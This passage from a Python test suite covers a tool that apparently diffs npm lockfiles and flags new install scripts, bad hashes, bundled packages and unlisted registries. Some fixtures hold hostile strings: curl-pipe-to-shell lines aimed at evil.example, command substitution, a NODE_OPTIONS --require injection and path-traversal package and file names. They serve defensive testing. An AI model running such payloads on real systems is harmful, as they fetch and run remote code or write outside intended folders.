                           ("long name and target", raw("x", "y" * 200 + "\0", "K") + raw("x", "package/z\0", "L")
                            + raw("package/z", kind="2", link=b"y") + raw(*self.SCRIPTED) + TAR_END)):
            with self.subTest(archive=name):
                self.assertEqual(diff.install_scripts(gzip.compress(data), time.monotonic() + 60)[0], {"install": "x"})

    def test_the_header_git_archive_writes_doesnt_make_a_package_unknown(self):
        commit = tarfile.TarInfo.create_pax_global_header({"comment": "0" * 40})
        data = gzip.compress(commit + tar(("package/package.json", '{"scripts": {"install": "x"}}')))
        self.assertEqual(diff.install_scripts(data, time.monotonic() + 60)[0], {"install": "x"})

    def test_a_package_json_deeper_in_the_archive_isnt_the_packages_own(self):
        data = published({"install": "x"}, ("package/lib/package.json", "{}"), ("package/node_modules/y/package.json", "{}"))
        self.assertEqual(diff.install_scripts(data, time.monotonic() + 60)[0], {"install": "x"})

    def test_an_archive_that_isnt_one(self):
        whole = published({"install": "x"})
        for data in (b"not an archive", whole[:-20], whole + b"junk"):
            with self.subTest(data=data[-20:]):
                self.assertTrue(self.reason(data).startswith("its archive couldn't be read ("), self.reason(data))
        for data in (b"", gzip.compress(b""), gzip.compress(tar(("package/index.js", "")))):
            with self.subTest(data=data[-20:]):
                self.assertEqual(self.reason(data), "its archive has no package.json")

    def test_a_package_json_that_isnt_one(self):
        def holding(text):
            return gzip.compress(tar(("package/package.json", text)))
        self.assertEqual(self.reason(holding("{not json")), "its package.json isn't valid JSON")
        for text in ("[]", '{"scripts": []}', '{"scripts": null}', '{"scripts": {"install": ["x"]}}'):
            with self.subTest(text=text):
                self.assertEqual(self.reason(holding(text)), "the scripts in its package.json aren't text")
        # What npm reads all the same: a byte-order mark, and a script this check doesn't look at.
        self.assertEqual(diff.install_scripts(holding('\ufeff{"scripts": {"test": 1, "install": "x"}}'),
                                              time.monotonic() + 60)[0], {"install": "x"})

    def test_each_size_limit(self):
        for limit, said in (("UNPACKED_LIMIT", "it unpacks to more than 0 MB"),
                            ("MANIFEST_LIMIT", "its package.json is over 0 MB")):
            with self.subTest(limit=limit), mock.patch.object(diff, limit, 10):
                self.assertEqual(self.reason(published({"install": "x"})), said)

    def test_a_spent_budget_asks_for_nothing(self):
        with mock.patch.object(diff, "SCRIPT_SECONDS", 0):
            found = self.bumped({}, {"install": "x"})
        said = "the 0 seconds this check has for reading packages ran out"
        self.assertEqual(found, [self.unknown(("1.3.9 and 1.3.8", said))])
        self.assertEqual(self.requested, [])

    def test_a_new_script_is_shown_when_the_old_version_cant_be_read(self):
        added = {"zz": pkg("zz", "2.0.0")}
        self.served[tgz("accepts", "1.3.9")] = self.served[tgz("zz", "2.0.0")] = {"install": "x"}
        self.served[tgz("accepts", "1.3.8")] = self.served[tgz("zz", "1.0.0")] = diff.Unread("no")
        report, summary = self.compare(
            tree(dict(DIRECT, zz="1"), dict(PACKAGES, zz=pkg("zz", "1.0.0"))),
            tree(dict(DIRECT, zz="2"), dict(PACKAGES, accepts=pkg("accepts", "1.3.9"), **added)))
        shown = "the install script in {} is x. Whether it's new is unknown"
        why = "install scripts unknown. {} couldn't be read: no"
        # Each script has a line of its own, and those come before why the old ones are unknown.
        self.assertEqual([f["detail"] for f in self.of(report, "NPM-INSTALL-SCRIPT")],
                         [shown.format("1.3.9"), shown.format("2.0.0"), why.format("1.3.8"), why.format("1.0.0")])
        self.assertEqual(summary.count("the `install` script in "), 2)
        self.assertIn("unknown for 2 packages, each for the same reason: no. They are `accepts`, `zz`", summary)

    def test_the_packages_share_one_budget(self):
        now, serve = [0], self.serve

        def slow(url, deadline):
            now[0] += 50
            return serve(url, deadline)
        added = {name: pkg(name, "1.0.0") for name in ("p1", "p2", "p3", "p4")}
        with mock.patch.object(diff.time, "monotonic", lambda: now[0]), mock.patch.object(self, "serve", slow):
            report, _ = self.compare(tree(), tree(dict(DIRECT, **{name: "1.0.0" for name in added}),
                                                  dict(PACKAGES, **added)))
        self.assertEqual([f["package"] for f in self.of(report, "NPM-INSTALL-SCRIPT")], ["p3", "p4"])
        self.assertEqual(len(self.requested), 3)

    def test_unpacking_counts_against_the_budget(self):
        with self.assertRaises(diff.Unread) as caught:
            diff.install_scripts(published({}), time.monotonic())
        self.assertIn("ran out", caught.exception.args[0])

    def test_nothing_is_asked_of_a_source_the_base_doesnt_list(self):
        def unlisted(registry):
            return ("it comes from {}, which the base branch doesn't list in registry_mirrors in .npm-dep-diff.json. "
                    "List it there if you approve it".format(registry))
        only = "it comes from {}, and only a registry's packages are read".format
        new = pkg("accepts", "1.3.9")
        for base_list, head_list, entry, said in (
                (None, None, new, unlisted(NPM)),
                (None, [NPM], new, unlisted(NPM)),
                ([MIRROR], [MIRROR], new, unlisted(NPM)),
                ([NPM], [NPM], pkg("accepts", "1.3.9", registry=ELSEWHERE), unlisted(ELSEWHERE)),
                ([NPM], [NPM, MIRROR], pkg("accepts", "1.3.9", registry=MIRROR), unlisted(MIRROR)),
                ([NPM], [NPM], {"version": "1.3.9", "resolved": "git+ssh://git@github.com/a/b.git#abc"}, only("git")),
                ([NPM], [NPM], {"version": "1.3.9", "resolved": "file:accepts.tgz"}, only("a local file")),
                ([NPM], [NPM], pkg("accepts", "1.3.9", resolved="https://files.example.com/a.tgz"), only("a tarball URL")),
                ([NPM], [NPM], {"version": "1.3.9"}, "the lockfile doesn't say where it comes from"),
                ([NPM], [NPM], pkg("accepts", "1.3.9", resolved=tgz("evil", "1.3.9")),
                 "its URL isn't the tarball of that package and version")):
            with self.subTest(base=base_list, head=head_list, entry=entry):
                self.setUp()
                sides = [tree(), tree(packages=dict(PACKAGES, accepts=entry))]
                for side, listed in zip(sides, (base_list, head_list)):
                    del side[diff.CONFIG]
                    if listed is not None:
                        side[diff.CONFIG] = {"registry_mirrors": listed}
                report, _ = self.compare(*sides)
                found = self.of(report, "NPM-INSTALL-SCRIPT")
                self.assertEqual([f["status"] for f in found], ["unknown"])
                self.assertRegex(found[0]["detail"], r"1\.3\.9( and 1\.3\.8)? couldn't be read: " + re.escape(said))
                # The version it replaces is on the public registry, so it's read only where the base lists that.
                self.assertEqual(self.requested, [self.OLD] if base_list == [NPM] else [])

    def test_a_mirrors_package_is_read_from_the_mirror(self):
        config = {diff.CONFIG: {"registry_mirrors": [MIRROR + "/"]}}
        old, new = (pkg("accepts", version, registry=MIRROR) for version in ("1.3.8", "1.3.9"))
        self.served[new["resolved"]] = {"install": "x"}
        report, _ = self.compare(tree(packages=dict(PACKAGES, accepts=old), **config),
                                 tree(packages=dict(PACKAGES, accepts=new), **config))
        self.assertEqual([f["status"] for f in self.of(report, "NPM-INSTALL-SCRIPT")], ["new"])
        self.assertEqual(self.requested, [new["resolved"], old["resolved"]])

    def test_a_login_in_the_lockfiles_url_isnt_sent(self):
        login = ":".join(["someone", "pw"]) + "@"
        entry = pkg("accepts", "1.3.9", resolved=self.NEW.replace("https://", "https://" + login))
        self.compare(tree(), tree(packages=dict(PACKAGES, accepts=entry)))
        self.assertEqual(self.requested, [self.NEW, self.OLD])

    def test_many_unknowns_dont_push_a_real_finding_out_of_the_summary(self):
        added = {"p{:02d}".format(i): pkg("p{:02d}".format(i), "1.0.0") for i in range(60)}
        self.served.update({entry["resolved"]: diff.Unread("its download failed ({})", "URLError")
                            for entry in added.values()})
        added["zz"] = pkg("zz", "1.0.0")
        self.served[added["zz"]["resolved"]] = {"install": "node x.js"}
        report, summary = self.compare(tree(), tree(dict(DIRECT, **{name: "1.0.0" for name in added}),
                                                    dict(PACKAGES, **added)))
        self.assertEqual([f["status"] for f in self.of(report, "NPM-INSTALL-SCRIPT")], ["new"] + ["unknown"] * 60)
        self.assertIn("`zz`: new `install` script in `1.0.0`: `node x.js`", summary)
        # They share a line, that says how many there are and why.
        self.assertIn("1 NPM-INSTALL-SCRIPT, 60 NPM-INSTALL-SCRIPT unknown, 61 NPM-ADDED", summary)
        self.assertIn("- **NPM-INSTALL-SCRIPT** unknown for 60 packages, each for the same reason: its download failed "
                      "(`URLError`). They are `p00`, `p01`, `p02`, `p03`, `p04`, and 55 more\n", summary)
        self.assertLess(summary.index("unknown for 60"), summary.index("NPM-ADDED** `p00`"))
        self.assertIn("- and {} more in the JSON report.".format(61 - 48), summary)

    def test_a_project_that_lists_no_registry_is_told_so_once_before_the_plain_additions(self):
        added = {"p{:03d}".format(i): pkg("p{:03d}".format(i), "1.0.0") for i in range(300)}
        sides = [tree(), tree(dict(DIRECT, **{name: "1.0.0" for name in added}), dict(PACKAGES, **added))]
        for side in sides:
            del side[diff.CONFIG]
        report, summary = self.compare(*sides)
        self.assertEqual(self.requested, [])
        rules = [f["rule"] for f in report["findings"]]
        self.assertEqual(rules.index("NPM-ADDED") - rules.index("NPM-INSTALL-SCRIPT"), 300)
        self.assertEqual(summary.count("List it there if you approve it"), 1)
        self.assertLess(summary.index("** unknown for 300 packages"), summary.index("NPM-ADDED** `p000`"))

    def test_an_archive_that_was_refused_comes_before_plain_additions(self):
        self.served[tgz("zz", "1.0.0")] = published({}, ("package/package.json", "{}"))
        added = {"a": pkg("a", "1.0.0"), "zz": pkg("zz", "1.0.0")}
        report, _ = self.compare(tree(), tree(dict(DIRECT, a="1", zz="1"), dict(PACKAGES, **added)))
        self.assertEqual([(f["rule"], f["package"]) for f in report["findings"]],
                         [("NPM-INSTALL-SCRIPT", "zz"), ("NPM-ADDED", "a"), ("NPM-ADDED", "zz")])

    def test_only_a_package_from_somewhere_unlisted_comes_after_the_other_warnings(self):
        """A pull request can put a package beneath one that bundles, so that one keeps its place."""
        alias = {"x": dict(pkg("evil", "1.0.0"), name="evil")}
        inside = {"f": dict(pkg("f", "1.0.0"), bundleDependencies=["b"]), "f/node_modules/b": pkg("b", "1.0.0")}
        elsewhere = {"b": pkg("b", "1.0.0", registry=ELSEWHERE)}
        for name, added, first in (("failed", {"b": pkg("b", "1.0.0")}, True), ("bundled", inside, True),
                                   ("no URL", {"b": {"version": "1.0.0"}}, True), ("unlisted", elsewhere, False)):
            with self.subTest(name=name):
                self.setUp()
                self.served[tgz("b", "1.0.0")] = diff.Unread("no")
                report, _ = self.compare(tree(), tree(dict(DIRECT, x="npm:evil@1.0.0", **{n: "1" for n in added if "/" not in n}),
                                                      dict(PACKAGES, **alias, **added)))
                order = [f["rule"] for f in report["findings"] if (f["rule"], f["package"]) in (
                    ("NPM-INSTALL-SCRIPT", "b"), ("NPM-ALIAS", "x"))]
                self.assertEqual(order, ["NPM-INSTALL-SCRIPT", "NPM-ALIAS"][::1 if first else -1])

    def test_a_package_nothing_was_asked_of_comes_after_every_other_warning(self):
        found = diff.Findings()
        for rule, asked in (("NPM-VERSION", None), ("NPM-ADDED", None), ("NPM-INSTALL-SCRIPT", False),
                            ("NPM-LOCK-WITHOUT-MANIFEST", None), ("NPM-INSTALL-SCRIPT", True), ("NPM-ALIAS", None),
                            ("ACTIONS-ADDED", None), ("ACTIONS-NEW-OWNER", None)):
            found.add(rule, "p", "x", reasons=() if asked is None else ((asked, "no", ()),))
        self.assertEqual([(item["rule"], reasons[0][0] if reasons else None)
                          for item, _template, _values, reasons in found.ordered()],
                         [("ACTIONS-NEW-OWNER", None), ("NPM-INSTALL-SCRIPT", True), ("NPM-ALIAS", None),
                          ("NPM-LOCK-WITHOUT-MANIFEST", None), ("NPM-INSTALL-SCRIPT", False), ("ACTIONS-ADDED", None),
                          ("NPM-ADDED", None), ("NPM-VERSION", None)])

    def test_a_package_that_can_come_inside_another_is_unknown(self):
        """npm unpacks it from the other's tarball, whatever URL the lockfile gives it."""
        said = "install scripts unknown. 1.0.0 couldn't be read: it can come inside f's own tarball, which this check " \
               "doesn't look in for it"
        outside = {"f": pkg("f", "1.0.0"), "b": pkg("b", "1.0.0")}
        for key in ("bundleDependencies", "bundledDependencies"):
            inside = {"f": dict(pkg("f", "1.1.0", {"b": "1.0.0"}), **{key: ["b"]}),
                      "f/node_modules/b": dict(pkg("b", "1.0.0"), inBundle=True),
                      "f/node_modules/b/node_modules/c": pkg("c", "1.0.0")}
            with self.subTest(key=key):
                self.setUp()
                # The base already has this version of b, from the registry. That one isn't this one.
                report, _ = self.compare(tree({"f": "1", "b": "1"}, outside),
                                         tree({"f": "1", "b": "1"}, dict(inside, b=outside["b"])))
                self.assertEqual([(f["package"], f["detail"]) for f in self.of(report, "NPM-INSTALL-SCRIPT")],
                                 [("b", said), ("c", said)])
                self.assertEqual(sorted(self.requested), [tgz("f", "1.0.0"), tgz("f", "1.1.0")])
        # A bump of the package it comes in brings another copy, whatever version it says it has. And one the base had
        # there isn't the registry's, so it's no baseline.
        def inside(version):
            return {"f": dict(pkg("f", version), bundleDependencies=["b"]), "f/node_modules/b": pkg("b", "1.0.0")}
        self.setUp()
        report, _ = self.compare(tree({"f": "1"}, inside("1.0.0")), tree({"f": "1"}, inside("1.1.0")))
        self.assertEqual([f["status"] for f in self.of(report, "NPM-INSTALL-SCRIPT")], ["unknown"])
        self.setUp()
        report, _ = self.compare(tree({"f": "1"}, inside("1.0.0")), tree({"b": "2"}, {"b": pkg("b", "2.0.0")}))
        self.assertEqual([f["status"] for f in self.of(report, "NPM-INSTALL-SCRIPT")], ["unknown"])
        self.assertEqual(self.requested, [tgz("b", "2.0.0")])
        # However many packages bundle one, those share a line, and the JSON names each.
        many = {}
        for i in range(60):
            many.update({"p%d" % i: dict(pkg("p%d" % i, "1.0.0"), bundleDependencies=["b"]),
                         "p%d/node_modules/b%d" % (i, i): pkg("b%d" % i, "1.0.0")})
        self.setUp()
        report, summary = self.compare(tree(), tree(DIRECT, dict(PACKAGES, **many)))
        self.assertIn("unknown for 60 packages, each for the same reason: it can come inside another package's own tarball",
                      summary)
        self.assertIn("inside p59's own tarball", json.dumps(report))
        # What a workspace bundles is for when it's published. npm installs its needs from the registry.
        packages = {"a": pkg("a", "1.0.0")}
        base, head = tree({"a": "1"}, packages), tree({"a": "1"}, packages)
        head["package-lock.json"]["packages"].update({
            "w": {"name": "w", "version": "1.0.0", "bundleDependencies": ["b"]}, "w/node_modules/b": pkg("b", "1.0.0")})
        self.setUp()
        self.compare(base, head)
        self.assertEqual(self.requested, [tgz("b", "1.0.0")])

    def test_packages_inside_an_archive_are_unknown_and_its_own_scripts_still_compared(self):
        for name in ("package/node_modules/c/package.json", "package/npm-shrinkwrap.json", "package/package-lock.json",
                     "package/Node_Modules/c/x", "package/lib/../node_modules/c/x", "package/NODE_M~1/c/x"):
            with self.subTest(name=name):
                self.setUp()
                self.assertEqual(self.bumped({}, published({"install": "x"}, (name, "{}"))), [
                    self.finding("new", "new install script in 1.3.9, which 1.3.8 didn't have: x", "install", None, "x"),
                    self.finding("unknown", "install scripts unknown for what's inside 1.3.9: it carries packages of its "
                                 "own, or a lockfile that lists some, and this check doesn't read those")])
        for name in ("package/lib/node_modules/c/package.json", "package/lib/package-lock.json", "package/node_modules.js"):
            with self.subTest(name=name):
                self.setUp()
                self.assertEqual(self.bumped({}, published({}, (name, "{}"))), [])

    def test_one_version_from_two_registries_is_read_from_both(self):
        listed = {diff.CONFIG: {"registry_mirrors": [NPM, ELSEWHERE]}}
        there = pkg("f", "1.0.0", registry=ELSEWHERE)
        self.served[there["resolved"]] = {"install": "x"}
        packages = {"f": pkg("f", "1.0.0"), "a": pkg("a", "1.0.0"), "a/node_modules/f": there}
        report, _ = self.compare(tree({"a": "1"}, {"a": packages["a"]}, **listed),
                                 tree({"a": "1", "f": "1"}, packages, **listed))
        self.assertEqual(sorted(self.requested), sorted([tgz("f", "1.0.0"), there["resolved"]]))
        self.assertEqual([f["status"] for f in self.of(report, "NPM-INSTALL-SCRIPT")], ["new"])

    def test_a_folder_nested_deeper_than_npm_nests_counts_as_bundled(self):
        for depth, bundled in ((diff.DEEPEST + 1, False), (diff.DEEPEST + 2, True)):
            path = "node_modules/" + "/node_modules/".join(["f"] * depth)
            self.assertEqual(diff.bundler({}, path), path if bundled else None)

    def test_every_hash_a_copy_is_listed_with_is_checked(self):
        nested = {"a": pkg("a", "1.0.0"), "f": pkg("f", "1.0.0"),
                  "a/node_modules/f": pkg("f", "1.0.0", integrity="sha512-other")}
        self.compare(tree({"a": "1"}, {"a": pkg("a", "1.0.0")}), tree({"a": "1", "f": "1"}, nested))
        self.assertEqual(sorted(self.hashes), ["sha512-f-1.0.0", "sha512-other"])
        self.assertEqual(self.requested, [tgz("f", "1.0.0")])
        self.setUp()
        self.bumped({}, {})
        self.assertEqual(sorted(self.hashes), ["sha512-accepts-1.3.8", "sha512-accepts-1.3.9"])

    def test_two_long_scripts_are_compared_once_however_many_copies_have_them(self):
        self.served.update({tgz("f", "1.0.0"): {"install": "x"}, tgz("f", "2.0.0"): {"install": "y"}})
        a = {"a": pkg("a", "1.0.0")}
        head = dict(a, **{"a/node_modules/" + "f/node_modules/" * i + "f": pkg("f", "2.0.0", integrity="sha512-x?%d" % i)
                          for i in range(5)})
        with mock.patch.object(diff, "differ_unseen", side_effect=diff.differ_unseen) as compared:
            self.compare(tree({"a": "1"}, dict(a, f=pkg("f", "1.0.0"))), tree({"a": "1"}, head))
        self.assertEqual((compared.call_count, len(self.hashes)), (1, 10))

    def test_the_same_thing_is_said_once(self):
        # Three replaced versions with one script between them, and one with none.
        served = {"v1_0_0": "old", "v1_1_0": "old", "v2_0_0": "new"}
        nested = "a/node_modules/f"
        self.assertEqual(self.statuses({"f": "1.0.0", nested: "1.1.0"}, {"a/node_modules/b/node_modules/f": "2.0.0"},
                                       **served), [("changed", "old", "new")])
        self.assertIn("from 1.0.0, 1.1.0 to 2.0.0", json.dumps(self.written()[0]))
        # Two copies of one version, listed with two hashes: one line, that names what needs either.
        self.setUp()
        self.served[tgz("f", "1.0.0")] = {"install": "x"}
        head = {"a": pkg("a", "1.0.0", {"f": "1"}), "b": pkg("b", "1.0.0", {"f": "1"}),
                "a/node_modules/f": pkg("f", "1.0.0"), "b/node_modules/f": pkg("f", "1.0.0", integrity="sha512-other")}
        base = {name: head[name] for name in ("a", "b")}
        with mock.patch.object(diff, "SHOWN_LIMIT", 1):  # and its text counts once
            report, _ = self.compare(tree({"a": "1", "b": "1"}, base), tree({"a": "1", "b": "1"}, head))
        self.assertEqual([(f["status"], f["via"]) for f in self.of(report, "NPM-INSTALL-SCRIPT")], [("new", ["a", "b"])])

    def test_a_script_shown_under_many_names_cant_fill_memory(self):
        self.served[tgz("evil", "1.0.0")] = {"install": "x" * 1000}
        names = ["n{:02d}".format(i) for i in range(20)]
        added = {name: dict(pkg("evil", "1.0.0"), name="evil") for name in names}
        with mock.patch.object(diff, "SHOWN_LIMIT", 5000):
            report, _ = self.compare(tree(), tree(dict(DIRECT, **{name: "npm:evil@1.0.0" for name in names}),
                                                  dict(PACKAGES, **added)))
        found = self.of(report, "NPM-INSTALL-SCRIPT")
        self.assertEqual([f["status"] for f in found], ["new"] * 5 + ["unknown"] * 15)
        self.assertIn("install scripts of evil 1.0.0 left out: this report shows at most", found[-1]["detail"])
        # One that doesn't fit leaves room for a smaller one, the old text counts too, and nothing is dropped unsaid.
        for old, new, expected in (({"install": "x" * 6}, {"install": "y" * 5, "postinstall": "z"}, ["new", "unknown"]),
                                   ({"install": "x" * 5}, {"install": "y" * 5}, ["changed"]),
                                   (diff.Unread("no"), {"install": "y" * 11}, ["unknown", "unknown"])):
            with self.subTest(old=old, new=new), mock.patch.object(diff, "SHOWN_LIMIT", 10):
                self.setUp()
                self.assertEqual(sorted(f["status"] for f in self.bumped(old, new)), expected)
        self.assertIn("install scripts of 1.3.9 left out", json.dumps(self.written()[0]))
        with mock.patch.object(diff, "SCRIPT_LIMIT", 999):
            self.assertEqual(self.reason(published({"install": "x" * 1000})), "one of its install scripts is over 0 KB")

    def test_the_bytes_have_to_be_the_ones_the_lockfile_hashes(self):
        def listed(kind, data):
            return kind + "-" + base64.b64encode(hashlib.new(kind, data).digest()).decode("ascii")
        data, other = published({"install": "x"}), published({"install": "y"})
        read = {}
        right, wrong = listed("sha512", data), listed("sha512", other)
        said = "what the registry sent doesn't match the lockfile's hash"
        odd = "the lockfile's hash for it is of a kind this check doesn't know"
        asked = []
        with mock.patch.object(diff, "download", lambda url, _deadline: asked.append(url) or data):
            for integrity, why in (("", None), (listed("sha1", data), None), (listed("sha256", data), None),
                                   (listed("sha384", data), None), (listed("sha256", other) + " " + right, None),
                                   (listed("sha1", data) + " " + listed("sha256", other), said),
                                   (listed("sha256", data) + " " + listed("sha384", other), said), (right + "?x", None),
                                   (right + " " + right + "?x", None), (listed("sha1", other) + " " + right, None),
                                   (wrong, said), (listed("sha1", data) + " " + wrong, said), ("sha512-", said),
                                   # npm takes either, and a machine can have the other one already.
                                   (wrong + " " + right, "the lockfile has more than one hash for it, and npm takes a "
                                    "package that matches any of them"),
                                   # npm counts sha224 as stronger than sha1.
                                   (right + "?x\ufeff" + wrong, "the lockfile's hash for it has a character no hash has"),
                                   ("md5-x", odd), ("SHA512-x", odd), (listed("sha1", data) + " sha224-x", odd)):
                with self.subTest(integrity=integrity):
                    self.assertEqual(diff.published_scripts("u", integrity, time.monotonic() + 60, read),
                                     (None, (why,)) if why else (({"install": "x"}, False), None))
        self.assertEqual(asked, ["u"])  # and however many ways it's listed, it's downloaded once

    def test_a_carried_package_under_the_name_npm_can_fall_back_on(self):
        """npm can drop a pax header it can't read, and then unpacks the file under the header's own name."""
        plain = "package/lib/" + "\u20ac" * 17000
        for hidden in ("package/node_modules/c/package.json", "package/npm-shrinkwrap.json"):
            with self.subTest(hidden=hidden):
                self.refused(self.FORM + "a file has two names, and only one is in node_modules or a lockfile",
                             pax=raw("x", record("path", plain), "x") + raw(hidden, "{}"),
                             gnu=raw("x", plain + "\0", "L") + raw(hidden, "{}"),
                             other_way=raw("x", record("path", hidden), "x") + raw("package/x", "{}"))

    def test_a_name_or_a_version_that_leads_elsewhere_on_the_registry_isnt_asked_for(self):
        for real, version in (("x%2f..%2f..%2fother/evil", "1.0.0"), ("evil", "1.0.0%2f..%2f..%2fx")):
            with self.subTest(real=real, version=version):
                self.setUp()
                self.compare(tree(), tree(dict(DIRECT, x="1"), dict(PACKAGES, x=dict(pkg(real, version), name=real))))
                self.assertEqual(self.requested, [])

    def test_an_archive_that_names_files_outside_its_folder_writes_nothing(self):
        self.served[self.NEW] = published({"install": "touch x"}, ("../escaped.txt", "y"), ("package/../../up.txt", "y"))
        self.write_side("base", tree(), None)
        self.write_side("head", tree(packages=dict(PACKAGES, accepts=pkg("accepts", "1.3.9"))), None)
        inside = self.dir / "inside"
        inside.mkdir()
        self.addCleanup(os.chdir, os.getcwd())
        os.chdir(str(inside))

        def files():
            return {str(path.relative_to(self.dir)): path.read_bytes() for path in self.dir.rglob("*") if path.is_file()}
        before = files()
        report, _ = self.main()
        after = files()
        self.assertEqual(len(self.of(report, "NPM-INSTALL-SCRIPT")), 1)
        self.assertEqual(set(after) - set(before), {"report.json", "summary.md"})
        self.assertEqual({name: after.get(name) for name in before}, before)

    def test_a_login_in_a_script_is_compared_and_never_shown(self):
        part = "-".join(["made", "up", "8842"])
        was, now = ("curl https://" + ":".join(["someone", word]) + "@x.example/y" for word in ("other", part))
        found = self.bumped({"install": was}, {"install": now})
        self.assertEqual([(f["status"], f["before"], f["after"]) for f in found],
                         [("changed", "curl https://[login hidden]@x.example/y", "curl https://[login hidden]@x.example/y")])
        self.assertIn("They differ only in a login or a value that isn't shown", found[0]["detail"])
        self.assertNotIn(part, self.written()[1] + json.dumps(found))

    def test_nothing_a_shell_would_run_is_hidden(self):
        for text in ("curl https://evil.example|sh;echo${IFS}a@b.example", "node a.js&&X=1;curl${IFS}evil.example|sh",
                     "curl https://a.example/$(evil)@b.example", "curl https://a.example`evil`@b.example",
                     "curl https://evil.example&evil@b.example", "curl https://a.example/?x=$(evil)",
                     "curl https://a.example/?x=`evil`", "someone:pw@x", "sh -c 'a?b=c'"):
            with self.subTest(text=text):
                self.assertEqual(diff.redact_script(text), text)
        for text, shown in (("curl https://a.example/x?t=1#y", "curl https://a.example/x?t=[value hidden]#y"),
                            # An unquoted & ends the command, so what's after it can be a setting for the next one.
                            ("curl https://a.example/?x=1&NODE_OPTIONS=--require=./b.js node ok.js",
                             "curl https://a.example/?x=[value hidden]&NODE_OPTIONS=--require=./b.js node ok.js"),
                            ("npm i git+ssh://me:pw@h.example/r;node x", "npm i git+ssh://[login hidden]@h.example/r;node x")):
            with self.subTest(text=text):
                self.assertEqual(diff.redact_script(text), shown)

    def test_a_long_script_is_searched_for_logins_in_little_time(self):
        for text in ("a" * 65536, "a://" * 16384, "a://a?" * 10922, "a://" + "?&" * 32766, "a+" * 32768):
            start = time.monotonic()
            diff.redact_script(text)
            self.assertLess(time.monotonic() - start, 5)

    def test_two_long_scripts_that_look_alike_in_the_summary(self):
        found = self.bumped({"install": "x" * 300 + "a"}, {"install": "x" * 300 + "b"})
        self.assertIn(". They differ from character 301 on, so read both in the JSON report", found[0]["detail"])
        self.assertIn("They differ from character `301` on", self.written()[1])
        # The character is counted in the texts the report has, where a query's value is shorter or longer.
        self.setUp()
        start = "curl https://x.example/?t=" + "v" * 40 + " "
        found = self.bumped({"install": start + "x" * 300 + "a"}, {"install": start + "x" * 300 + "b"})
        shown = os.path.commonprefix([found[0]["before"], found[0]["after"]])
        self.assertIn("character {} on".format(len(shown) + 1), found[0]["detail"])

    def test_one_package_that_is_unknown_twice_for_one_reason(self):
        self.served.update({tgz("f", version): diff.Unread("no") for version in ("1.0.0", "2.0.0")})
        head = {"a": pkg("a", "1.0.0"), "f": pkg("f", "1.0.0"), "a/node_modules/f": pkg("f", "2.0.0")}
        _report, summary = self.compare(tree({"a": "1"}, {"a": head["a"]}), tree({"a": "1", "f": "1"}, head))
        self.assertIn("- **NPM-INSTALL-SCRIPT** unknown 2 times for `f`, each for the same reason: no\n", summary)

    def test_a_folder_named_in_another_script_isnt_the_packages_own(self):
        name = "package/\u6587\u6863/"
        found = self.bumped({}, published({"install": "x"}, (name + "package.json", "{}"), (name + "node_modules/x", "")))
        self.assertEqual([f["status"] for f in found], ["new"])

    def test_a_git_package_with_no_version_says_it_comes_from_git(self):
        with self.assertRaises(diff.NotAsked) as caught:
            diff.package_url({"resolved": "git+ssh://git@github.com/o/f.git#" + "a" * 40}, "f", [NPM])
        self.assertIn("only a registry's packages are read", caught.exception.args[0])


class Registry(http.server.BaseHTTPRequestHandler):
    """A registry on 127.0.0.1 that misbehaves in the way each path names."""

    def do_GET(self):
        self.server.seen.append((self.path, dict(self.headers)))
        getattr(self, self.path.strip("/"))()

    def answer(self, code, **headers):
        self.send_response(code)
        for name, value in headers.items():
            self.send_header(name.replace("_", "-"), value)
        self.end_headers()

    def whole(self):
        self.answer(200, Content_Length="4")
        self.wfile.write(b"body")

    def unsized(self):
        self.answer(200)
        self.wfile.write(b"body")

    def short(self):
        self.answer(200, Content_Length="100")
        self.wfile.write(b"body")

    def moved(self):
        self.answer(302, Location="/whole", Content_Length="0")

    def missing(self):
        self.answer(404, Content_Length="0")

    def silent(self):
        self.server.done.wait(5)

    def trickle(self):
        self.wfile.write(b"HTTP/1.1 200 OK\r\nX: ")
        while not self.server.done.wait(0.05):
            try:
                self.wfile.write(b"x")
                self.wfile.flush()
            except OSError:
                return

    def huge(self):
        self.answer(200, Content_Length=str(10 ** 12))

    def endless(self):
        self.answer(200)
        try:
            for _ in range(self.server.blocks):
                self.wfile.write(b"x" * 65536)
                self.server.sent += 1
        except OSError:
            pass  # the check hung up
        finally:
            self.server.done.set()

    def log_message(self, *_args):
        pass


class Download(unittest.TestCase):
    def setUp(self):
        # Whatever proxy this machine has, a request to 127.0.0.1 goes straight there.
        straight = mock.patch.dict(os.environ, {"no_proxy": "*"})
        straight.start()
        self.addCleanup(straight.stop)
        self.server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Registry)
        self.server.seen, self.server.sent, self.server.blocks, self.server.done = [], 0, 1000, threading.Event()
        thread = threading.Thread(target=self.server.serve_forever, daemon=True)
        thread.start()
        self.addCleanup(thread.join, 10)
        self.addCleanup(self.server.server_close)
        self.addCleanup(self.server.shutdown)

    def fetch(self, path, seconds=30):
        return diff.download("http://127.0.0.1:{}/{}".format(self.server.server_port, path), time.monotonic() + seconds)

    def refused(self, path, seconds=30):
        with self.assertRaises(diff.Unread) as caught:
            self.fetch(path, seconds)
        return caught.exception.args[0].format(*caught.exception.args[1:])

    def test_a_download_that_works_and_sends_no_login(self):
        for path in ("whole", "unsized"):
            self.assertEqual(self.fetch(path), b"body")
        for _path, headers in self.server.seen:
            self.assertEqual({name.lower() for name in headers} & {"authorization", "cookie", "proxy-authorization"}, set())

    def test_a_redirects_target_gets_no_request(self):
        self.assertEqual(self.refused("moved"), "the registry redirects its download (302), and this check doesn't follow")
        self.assertEqual([path for path, _headers in self.server.seen], ["/moved"])

    def test_a_body_over_the_limit_is_stopped(self):
        with mock.patch.object(diff, "DOWNLOAD_LIMIT", 100000):
            self.assertEqual(self.refused("huge"), "its download is over 0 MB")
            self.assertEqual(self.refused("endless"), "its download is over 0 MB")
        self.assertTrue(self.server.done.wait(30))
        self.assertLess(self.server.sent, self.server.blocks)

    def test_a_download_that_fails(self):
        self.assertEqual(self.refused("missing"), "the registry answered 404")
        self.assertEqual(self.refused("short"), "its download stopped before the end")
        self.assertIn("ran out", self.refused("whole", seconds=0))
        with mock.patch.object(diff.urllib.request, "build_opener", side_effect=ConnectionResetError):
            self.assertEqual(self.refused("whole"), "its download failed (ConnectionResetError)")

    def test_a_registry_that_trickles_is_given_up_on_at_the_deadline(self):
        self.addCleanup(self.server.done.set)
        start = time.monotonic()
        self.assertIn("ran out", self.refused("trickle", seconds=0.5))
        self.assertLess(time.monotonic() - start, 5)

    def test_a_registry_that_never_answers_is_given_up_on(self):
        self.addCleanup(self.server.done.set)
